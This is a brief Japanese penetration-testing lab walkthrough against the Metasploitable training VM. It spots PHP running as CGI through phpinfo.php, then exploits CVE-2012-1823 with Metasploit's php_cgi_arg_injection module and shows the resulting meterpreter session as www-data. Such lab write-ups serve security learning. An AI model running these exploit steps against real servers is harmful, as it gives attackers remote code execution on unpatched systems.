対象ポート：80

```
http://[対象IP]/phpinfo.php
```

上記にアクセスができることにより、PHPが動いていること、  
また、PHPのバージョン、CGI環境で動いていることがわかる

上記環境には下記脆弱性が存在する  
[CGI版PHPにリモートからスクリプト実行を許す脆弱性(CVE-2012-1823)](https://blog.tokumaru.org/2012/05/php-cgi-remote-scripting-cve-2012-1823.html)

上記利用し攻撃

## Kali Linux

```
root@kali:~# msfconsole

msf5 > use exploit/multi/http/php_cgi_arg_injection
msf5 exploit(multi/http/php_cgi_arg_injection) > set rhost [対象IP]
msf5 exploit(multi/http/php_cgi_arg_injection) > exploit

meterpreter > pwd
/var/www
meterpreter > getuid
Server username: www-data (33)
meterpreter > sysinfo
Computer    : metasploitable
OS          : Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686
Meterpreter : php/linux
```